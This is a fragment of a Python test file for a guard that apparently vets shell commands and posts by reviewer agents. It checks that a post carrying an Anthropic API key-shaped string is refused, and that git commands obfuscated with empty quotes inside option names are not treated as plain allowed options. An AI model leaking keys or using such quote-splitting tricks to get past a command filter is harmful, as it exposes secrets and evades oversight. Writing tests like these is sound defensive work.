    assert verdict(tool, {field: path}, POSIX) is not None


@pytest.mark.parametrize("agent", REVIEWERS)
def test_a_posted_anthropic_key_prefix_with_a_tail_is_refused(agent):
    """The Anthropic key prefix counts like the others, built at run time."""
    prefix = "sk-" + "ant-"
    body = "key: " + prefix + "aB3_-" * 4
    assert shell(post(agent, body=body), agent) is not None
    assert shell(post(agent, body="the prefix " + prefix + " alone"), agent) is None


@pytest.mark.parametrize("agent", REVIEWERS)
@pytest.mark.parametrize(
    "command",
    [
        "git log --forma''t='%h'",
        "git log ''--format='%h'",
        "git log --format=''x",
        "git log --date=''iso",
    ],
)
def test_empty_quote_shapes_do_not_make_a_plain_option(agent, command):
    """An empty quote inside an option name or value is refused."""
    assert shell(command, agent) == not_listed(agent)
